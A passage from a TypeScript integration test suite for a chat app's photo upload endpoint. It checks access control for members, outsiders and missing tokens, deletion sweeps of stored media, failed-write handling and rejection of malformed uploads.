      });
      expect(res.status).toBe(403);
      expect(res.body.equals(storedBytes)).toBe(false);
      expect(res.body.length).toBeLessThan(storedBytes.length);
    });

    it('A MEMBER OF A DIFFERENT CONVERSATION is refused, through their own conversation and through the victim’s', async () => {
      // Their own conversation id: they pass the membership test, and the
      // media row is not in that conversation.
      const ownPath = await raw(origin, {
        method: 'GET',
        path: fetchUrl(ID2.conversation, mediaId),
        headers: bearer(ID2.outsider),
      });
      expect(ownPath.status).toBe(404);
      expect(ownPath.body.equals(storedBytes)).toBe(false);

      // The victim's conversation id: the media row matches and they are not
      // a member of it.
      const victimPath = await raw(origin, {
        method: 'GET',
        path: fetchUrl(ID.conversation, mediaId),
        headers: bearer(ID2.outsider),
      });
      expect(victimPath.status).toBe(403);
      expect(victimPath.body.equals(storedBytes)).toBe(false);
    });

    it('the STATEMENT never hands a non-member the object_path at all', async () => {
      // Not "the service decided not to use it" — the gate is inside the
      // `visible` CTE, so for a non-member the path does not leave Postgres.
      const [refused] = await ds.query(FIND_MEDIA_FOR_MEMBER, [
        ID.conversation,
        ID.stranger,
        mediaId,
      ]);
      expect(refused.is_member).toBe(false);
      expect(refused.object_path).toBeNull();
      expect(refused.content_type).toBeNull();

      // The control: for a member the same statement does return it, so the
      // nulls above are the gate and not an empty table.
      const [allowed] = await ds.query(FIND_MEDIA_FOR_MEMBER, [
        ID.conversation,
        ID.listener,
        mediaId,
      ]);
      expect(allowed.is_member).toBe(true);
      expect(allowed.object_path).toBe(row.object_path);
    });

    it('no bearer token is a 401, and 401 is not 404', async () => {
      const res = await raw(origin, {
        method: 'GET',
        path: fetchUrl(ID.conversation, mediaId),
      });
      // Spelt out because a 404 here would mean MediaController is not
      // registered, and an unregistered controller looks exactly as
      // "rejected" as a guarded one.
      expect(res.status).not.toBe(404);
      expect(res.status).toBe(401);

      const up = await raw(origin, {
        method: 'POST',
        path: uploadUrl(ID.conversation),
        body: jpegWithGps(),
      });
      expect(up.status).toBe(401);
      expect(await mediaRows(ds)).toHaveLength(1);
    });

    it('a token for an account that no longer exists is a 401', async () => {
      // The strategy reads the real users table, so this is the suspended /
      // deleted account path rather than a signature check.
      const res = await raw(origin, {
        method: 'GET',
        path: fetchUrl(ID.conversation, mediaId),
        headers: bearer(ABSENT_MEDIA),
      });
      expect(res.status).toBe(401);
    });

    it('an absent media id in a conversation the caller IS in is a 404', async () => {
      const res = await raw(origin, {
        method: 'GET',
        path: fetchUrl(ID.conversation, ABSENT_MEDIA),
        headers: bearer(ID.sharer),
      });
      expect(res.status).toBe(404);
    });

    it.each([
      ['the raw object path at the API root', (p: string) => `/${p}`],
      ['the raw object path under the prefix', (p: string) => `/api/v1/${p}`],
      ['a media-looking static prefix', (p: string) => `/media/${p}`],
      ['the file name alone', (p: string) => `/${p.split('/').pop()}`],
    ])('%s is NOT reachable: there is no static middleware', async (_n, build) => {
      const res = await raw(origin, {
        method: 'GET',
        path: build(row.object_path),
        headers: bearer(ID.sharer),
      });
      expect(res.status).toBe(404);
      expect(res.body.equals(storedBytes)).toBe(false);
    });
  });

  // ------------------------------------------------------------------
  // The sweep must be able to collect what this writes.
  // ------------------------------------------------------------------
  describe('the row this writes is collectable by the real sweep', () => {
    it('step 2 unlinks the bytes and sets deleted_at, and the fetch then 404s', async () => {
      const res = await upload(ID.sharer, ID.conversation, jpegWithGps());
      expect(res.status).toBe(201);
      const mediaId = res.json().mediaId;
      const [row] = await mediaRows(ds);
      const absolute = path.join(mediaRoot, row.object_path);
      await expect(fs.stat(absolute)).resolves.toBeDefined();

      // Make it due. purge_at is the only thing step 2 selects on.
      await ds.query(
        `UPDATE conversation_media SET purge_at = NOW() - INTERVAL '1 hour'`,
      );

      // THE REAL SWEEP, from the real module, with the real media.root.
      const sweep = app.get(ConversationsSweep);
      const result = await sweep.runOnce();
      expect(result.mediaUnlinked).toBe(1);
      expect(result.mediaUnlinkFailed).toBe(0);
      expect(result.alarms).toBe(0);

      // The bytes are gone from the real filesystem.
      await expect(fs.stat(absolute)).rejects.toMatchObject({ code: 'ENOENT' });
      const [after] = await mediaRows(ds);
      expect(after.deleted_at).not.toBeNull();

      // And serving now 404s rather than erroring on a missing file.
      const got = await raw(origin, {
        method: 'GET',
        path: fetchUrl(ID.conversation, mediaId),
        headers: bearer(ID.sharer),
      });
      expect(got.status).toBe(404);
    });

    it('step 1 dooms it when the conversation closes, so a left thread takes its photos', async () => {
      const res = await upload(ID.sharer, ID.conversation, jpegWithGps());
      expect(res.status).toBe(201);
      const [row] = await mediaRows(ds);
      const absolute = path.join(mediaRoot, row.object_path);

      // One of the two people leaves.
      await ds.query(`UPDATE conversations SET closed_at = NOW() WHERE id = $1`, [
        ID.conversation,
      ]);
      const sweep = app.get(ConversationsSweep);
      const result = await sweep.runOnce();
      // Step 1 pulls purge_at forward, step 2 collects it in the SAME run —
      // which only works because this writer's path shape is one
      // resolveUnderRoot() accepts.
      expect(result.mediaDoomed).toBe(1);
      expect(result.mediaUnlinked).toBe(1);
      await expect(fs.stat(absolute)).rejects.toMatchObject({ code: 'ENOENT' });
    });
  });

  // ------------------------------------------------------------------
  // The two ways a half-written upload can fail, and which was chosen.
  // ------------------------------------------------------------------
  describe('a failed write leaves a 404, never bytes nothing can find', () => {
    it('an unusable media.root writes NOTHING: no row and no bytes', async () => {
      // A real failure, not a mocked one: the configured root is a regular
      // file, so mkdir() of the user subtree raises ENOTDIR. The mkdir is
      // deliberately BEFORE the INSERT so this common misconfiguration leaves
      // the table untouched.
      const deadRootDir = await fs.mkdtemp(path.join(os.tmpdir(), 'media-dead-'));
      const deadRoot = path.join(deadRootDir, 'root-is-a-file');
      await fs.writeFile(deadRoot, 'not a directory');

      await app.close();
      const built = await buildApp({ root: deadRoot });
      app = built.app;
      origin = built.origin;
      try {
        const res = await upload(ID.sharer, ID.conversation, jpegWithGps());
        expect(res.status).toBe(500);
        // NOT a bad_media verdict: this is our fault, and telling the client
        // "Photo could not be sent" would make the person retake a photo that
        // was fine.
        expect(res.json()?.verdict).toBeUndefined();
        expect(await mediaRows(ds)).toEqual([]);
      } finally {
        await fs.rm(deadRootDir, { recursive: true, force: true });
      }
    });

    it('a row whose bytes are absent is a 404, and the sweep then tidies the row', async () => {
      // The remaining window: INSERT committed, file write never happened.
      // Constructed directly, because the only way to reach it through the
      // endpoint is to crash the process mid-request.
      await rawMediaRow(ds, {
        id: ABSENT_MEDIA,
        conversationId: ID.conversation,
        uploaderId: ID.sharer,
        objectPath: `users/${ID.sharer}/${ABSENT_MEDIA}`,
        purgeAtInterval: '-1 hour',
      });
      const rows = await mediaRows(ds);
      expect(rows).toHaveLength(1);
      expect(rows[0].deleted_at).toBeNull();
      expect(await filesUnder(mediaRoot)).toEqual([]);

      const got = await raw(origin, {
        method: 'GET',
        path: fetchUrl(ID.conversation, ABSENT_MEDIA),
        headers: bearer(ID.sharer),
      });
      // A 404, which is the side of the trade this writer chose. The other
      // order would have left bytes with no row — invisible to every deletion
      // path this product has, and therefore permanent.
      expect(got.status).toBe(404);

      // SELF-HEALING: the sweep treats ENOENT as success and the row goes.
      const result = await app.get(ConversationsSweep).runOnce();
      expect(result.mediaUnlinked).toBe(1);
      expect(result.mediaUnlinkFailed).toBe(0);
      const [after] = await mediaRows(ds);
      expect(after.deleted_at).not.toBeNull();
    });
  });

  // ------------------------------------------------------------------
  // D8: a refusal is visible, and it is not a 500.
  // ------------------------------------------------------------------
  describe('D8 — every refusal is a visible bad_media, never a 500', () => {
    it.each([
      ['a PDF', () => Buffer.from('%PDF-1.7\n%%EOF\n'), 415, 'unsupported_type'],
      [
        'an oversize body',
        () => {
          const b = Buffer.alloc(MAX_UPLOAD_BYTES + 1, 0x41);
          b[0] = 0xff;
          b[1] = 0xd8;
          b[2] = 0xff;
          return b;
        },
        413,
        'too_large',
      ],
      ['no bytes', () => Buffer.alloc(0), 400, 'empty'],
      [
        'a truncated JPEG',
        () => jpegWithGps().subarray(0, 300),
        400,
        'malformed_image',
      ],
    ])(
      '%s is refused with a 4xx carrying verdict bad_media',
      async (_name, make: any, status: any, reason: any) => {
        const res = await upload(ID.sharer, ID.conversation, make());
        expect(res.status).toBe(status);
        expect(res.status).toBeLessThan(500);
        expect(res.json()).toMatchObject({ verdict: 'bad_media', reason });
      },
    );

    it('a mediaId that was never issued gives POST /messages the bad_media verdict, not a 500', async () => {
      const sent = await raw(origin, {
        method: 'POST',
        path: `/api/v1/conversations/${ID.conversation}/messages`,
        headers: { 'Content-Type': 'application/json', ...bearer(ID.sharer) },
        body: Buffer.from(JSON.stringify({ n: 1, mediaId: ABSENT_MEDIA })),
      });
      expect(sent.status).toBe(200);
      expect(sent.json().verdict).toBe('bad_media');
    });

    it('one member cannot send the OTHER member’s upload', async () => {
      // SEND_MESSAGE requires md.uploader_id = the sender
      // (conversations.sql.ts). So a mediaId is not a bearer token for a
      // message either.
      const res = await upload(ID.sharer, ID.conversation, jpegWithGps());
      expect(res.status).toBe(201);
      const sent = await raw(origin, {
        method: 'POST',
        path: `/api/v1/conversations/${ID.conversation}/messages`,
        headers: { 'Content-Type': 'application/json', ...bearer(ID.listener) },
        body: Buffer.from(JSON.stringify({ n: 1, mediaId: res.json().mediaId })),
      });
      expect(sent.status).toBe(200);
      expect(sent.json().verdict).toBe('bad_media');
    });
  });
});
